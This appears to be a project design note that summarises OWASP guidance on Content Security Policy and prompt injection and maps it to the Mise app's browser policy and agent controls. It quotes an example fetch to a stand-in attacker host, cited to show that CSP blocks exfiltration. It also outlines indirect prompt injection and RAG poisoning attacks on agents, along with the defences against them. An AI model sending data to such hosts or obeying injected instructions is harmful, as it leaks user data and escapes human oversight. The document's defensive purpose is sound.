# CSP (OWASP) and prompt-injection defences (OWASP)

Retrieved 2026-12-10. The OWASP pages were read as summaries; the CSP behaviour below was then
**verified in Chromium** by `examples/01`.

Sources:
- OWASP Content Security Policy Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- OWASP LLM Prompt Injection Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html
- MDN, Content-Security-Policy: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy

## CSP: what OWASP says it is for

A defence-in-depth layer against XSS and clickjacking. It restricts:
1. **inline scripts**
2. **remote scripts** (only allowed origins)
3. **unsafe JavaScript** (`eval`-style text-to-code)
4. **form submissions** (`form-action`)
5. **objects** (`object-src 'none'`)

Delivery: the `Content-Security-Policy` header (preferred), `Content-Security-Policy-Report-Only`
for trials, or `<meta>` (which can't use `frame-ancestors`, report directives or sandbox). Prefer a
**strict** policy. Use `frame-ancestors` against framing and `upgrade-insecure-requests`. CSP
doesn't replace output encoding or other good practice.

## Mise's policy (set in netlify.toml; Functions set their own headers)

```
default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; worker-src 'self' blob:;
connect-src 'self'; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; font-src 'self';
object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'; upgrade-insecure-requests
```

Verified by running `examples/01` (Chromium, DuckDB-WASM 1.32.0):
- DuckDB-WASM boots and runs SQL with `'wasm-unsafe-eval'`. **`'unsafe-eval'` is not needed.**
- **Without `'wasm-unsafe-eval'`, `db.instantiate()` never settles**. There is no rejection; it hangs.
  The app must wrap instantiate in a timeout and show an error, or users see a frozen spinner.
- `connect-src 'self'` blocks `fetch('https://evil.example/...')`, so even injected script
  can't send file contents off-site. The browser only talks to our own `/api/*` Functions.
  This is the technical enforcement of the privacy promise.
- An injected inline `<script>` doesn't run (`script-src-elem` violation).
- Vite builds use no import map or inline scripts. If one is ever needed, allow it by
  `'sha256-…'` hash, never with `'unsafe-inline'`.
- `style-src 'unsafe-inline'` is a known compromise (ECharts and React set inline styles).
  Revisit it in the release review.

## Prompt injection (OWASP), applied to the Agent Console and insights

OWASP impacts: bypassed safety controls, unauthorised data access, system-prompt leakage.
Attack types: direct and **remote/indirect** (instructions hidden in files, web pages or repo
content the model reads), encoding/obfuscation, multilingual attacks, RAG poisoning.
Recommended defences: **least privilege**, **structured prompts that separate instructions from
data**, input validation, **output monitoring/screening**, **human-in-the-loop** for risky
actions, continuous monitoring and testing.

How Mise maps to that:
| OWASP defence | Mise control |
|---|---|
| Least privilege | Agents in `/agents` have read + `propose_change` tools only. The PAT is one repo, Contents R/W only |
| Human in the loop | Nothing is committed without a super_admin clicking Approve on the diff |
| Separate instructions from data | Repo files and user text go in clearly delimited data blocks; tool results are never treated as instructions |
| Output screening | Server-side path allow/deny lists (`examples/02`), a secret scan of the diff, size caps |
| Remote injection via repo content | `.claude/**`, `CLAUDE.md`, `knowledge/**` and `docs/decisions.md` are denied, so an injected instruction can't make an agent rewrite its own guidance |
| Insights | The model only phrases sentences from aggregates with `{placeholders}`; a digit validator rejects any number the model writes (see insight-writer knowledge) |
